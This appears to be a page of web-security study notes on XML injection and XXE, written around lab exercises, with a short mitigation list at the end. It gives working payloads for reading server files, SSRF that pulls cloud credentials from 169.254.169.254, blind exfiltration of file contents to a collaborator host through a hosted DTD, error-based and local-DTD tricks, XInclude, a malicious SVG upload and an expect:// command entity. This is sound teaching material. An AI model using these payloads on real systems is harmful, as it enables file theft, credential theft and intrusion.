[Home](../README.md) / [All topics](README.md) / Injection

# XML injection and XXE

> **In plain words:** A crafted XML message makes the server read files or contact other systems.

## XML basics

- **XML** stores and transfers data in tags, in a tree structure. JSON has replaced it in many places.
- **Entities** are placeholders. For example, `&lt;` stands for `<`.
- A **DTD** describes the structure of a document. It is declared with `DOCTYPE`.
- **Custom entities** are defined in the DTD.
- **External entities** load their value from a file or URL using the `SYSTEM` keyword.

**XML injection** changes the XML an app processes, to alter its behaviour or read data.

## XXE injection

XML external entity (XXE) injection abuses external entities. It can read files on the server or make the server contact other systems.

### 1. Read files

A stock check sends this XML:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<stockCheck><productId>381</productId></stockCheck>
```

1. Add a `DOCTYPE` with an external entity that points to a file.
2. Use that entity in a value that appears in the reply:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck><productId>&xxe;</productId></stockCheck>
```

3. The reply contains the file.

### 2. Reach internal systems (SSRF)

This lab uses the AWS EC2 metadata address.

1. Add the entity between the XML declaration and `stockCheck`:

```xml
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "http://169.254.169.254/"> ]>
```

2. Replace the product number with `&xxe;`. The error message shows a folder name.
3. Add each folder to the URL until you reach:

```text
http://169.254.169.254/latest/meta-data/iam/security-credentials/admin
```

4. The reply contains the `SecretAccessKey`.

### 3. Blind XXE

The app is vulnerable but does not show the entity's value.

#### Detect it with an external server

1. Point the entity at Burp Collaborator and use `&xxe;` as the product ID:

```xml
<!DOCTYPE stockCheck [ <!ENTITY xxe SYSTEM "http://YOUR-COLLABORATOR"> ]>
```

2. If normal entities are blocked, use a parameter entity. It is called inside the DTD, so the product ID stays unchanged:

```xml
<!DOCTYPE stockCheck [<!ENTITY % xxe SYSTEM "http://YOUR-COLLABORATOR"> %xxe; ]>
```

3. DNS or HTTP requests in Collaborator confirm the flaw.

#### Send data to an external server

1. Host this DTD on the exploit server:

```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://YOUR-COLLABORATOR/?x=%file;'>">
%eval;
%exfil;
```

2. Copy its URL and send this in the stock check:

```xml
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "YOUR-DTD-URL"> %xxe;]>
```

How it works:

- `file` holds the file contents.
- `eval` creates a new entity called `exfil`.
- `exfil` requests a URL that contains the file contents.

#### Read data through an error message

Host this DTD and load it in the same way:

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

The server tries to open a file that does not exist. The error message includes the "file name", which is really the contents of `/etc/passwd`.

#### Reuse a DTD already on the server

This helps when outgoing connections are blocked. An internal DTD may redefine an entity from an external DTD, and that external DTD can be a local file.

```xml
<!DOCTYPE message [
<!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
<!ENTITY % ISOamso '
<!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
<!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
&#x25;eval;
&#x25;error;
'>
%local_dtd;
]>
```

- `local_dtd` loads a DTD that exists on the server.
- `ISOamso` is already defined there. It is redefined to contain the error trick above.
- Loading `local_dtd` runs the new definition.

### 4. Hidden places to test

XML is sometimes added on the server, so you do not see it in the request. Try a URL-encoded entity such as `%26entity;` in a value. An "entities are not allowed" message shows that an XML parser is in use.

#### XInclude

The app may place your value inside its own XML, for example in a SOAP request. You cannot add a `DOCTYPE`, but XInclude works inside a single value. Replace the product ID with:

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>
```

**SOAP** is an XML-based message format with an envelope, a header and a body. It can run over HTTP or SMTP.

#### File upload

DOCX and SVG files contain XML. An image feature may accept SVG even if it only expects PNG or JPEG.

1. Save this as an `.svg` file:

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname" > ]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1">
<text font-size="16" x="0" y="16">&xxe;</text>
</svg>
```

2. Upload it as the avatar on a comment.
3. Open the image. It displays the server's host name.

### 5. Change the content type

Some apps that expect form data also accept XML. Try sending the same data both ways:

```http
POST /action HTTP/1.0
Content-Type: application/x-www-form-urlencoded
Content-Length: 7

foo=bar
```

```http
POST /action HTTP/1.0
Content-Type: text/xml
Content-Length: 52

<?xml version="1.0" encoding="UTF-8"?><foo>bar</foo>
```

If the second one works, test it for XXE.

### Can XXE run commands?

Rarely. In PHP it is possible if the `expect` extension is installed and its `expect://` wrapper is available:

```xml
<!ENTITY xxe SYSTEM "expect://id">
```

## Mitigation

- Disable external entities in the XML parser.
- Disable DTDs (`DOCTYPE`) completely if they are not needed.
- Validate XML input and reject external entity declarations.
- Use JSON where possible.
- Run the parser with the least privileges.
- Block unnecessary outgoing connections.
- Keep XML libraries updated.

---

Previous: [OS command injection](11-os-command-injection.md) | Next: [XPath injection](13-xpath-injection.md)
